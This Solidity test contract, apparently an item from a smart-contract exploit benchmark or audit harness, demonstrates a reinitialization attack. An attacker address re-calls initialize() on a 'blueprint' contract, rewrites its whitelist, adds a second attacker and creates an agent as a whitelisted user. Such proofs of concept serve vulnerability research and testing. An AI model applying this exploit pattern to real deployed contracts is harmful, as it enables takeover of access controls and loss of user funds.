// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_230_L06_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant SECOND_ATTACKER = address(0xCAFE);
    uint256 constant TOKEN_ID = 1;
    bytes32 constant NEW_PROJECT_ID = bytes32(uint256(0x1234));

    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupNFT();

        bool ok = _attemptReinitialize();
        assertTrue(ok, "reinitialize failed");

        _takeoverWhitelist();
        _createAgentAsWhitelisted();
    }

    function _setupNFT() internal {
        nft = new MockERC721();
        nft.mint(ATTACKER, TOKEN_ID);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _attemptReinitialize() internal returns (bool) {
        vm.prank(ATTACKER);
        return _bypass(
            "reinitializeBlueprintV5",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );
    }

    function _takeoverWhitelist() internal {
        vm.startPrank(ATTACKER);

        address[] memory wl = new address[](1);
        wl[0] = ATTACKER;
        blueprint.setWhitelistAddresses(wl);
        blueprint.addWhitelistAddress(SECOND_ATTACKER);

        assertTrue(blueprint.isWhitelistUser(ATTACKER), "attacker not whitelisted");
        assertTrue(blueprint.isWhitelistUser(SECOND_ATTACKER), "second attacker not whitelisted");

        vm.stopPrank();
    }

    function _createAgentAsWhitelisted() internal {
        vm.prank(ATTACKER);
        blueprint.createAgentWithWhitelistUsers(
            NEW_PROJECT_ID,
            "base64Proposal",
            address(0),
            "serverURL",
            TOKEN_ID
        );

        assertTrue(blueprint.isWhitelistUser(ATTACKER), "attacker whitelist status lost");
    }
}
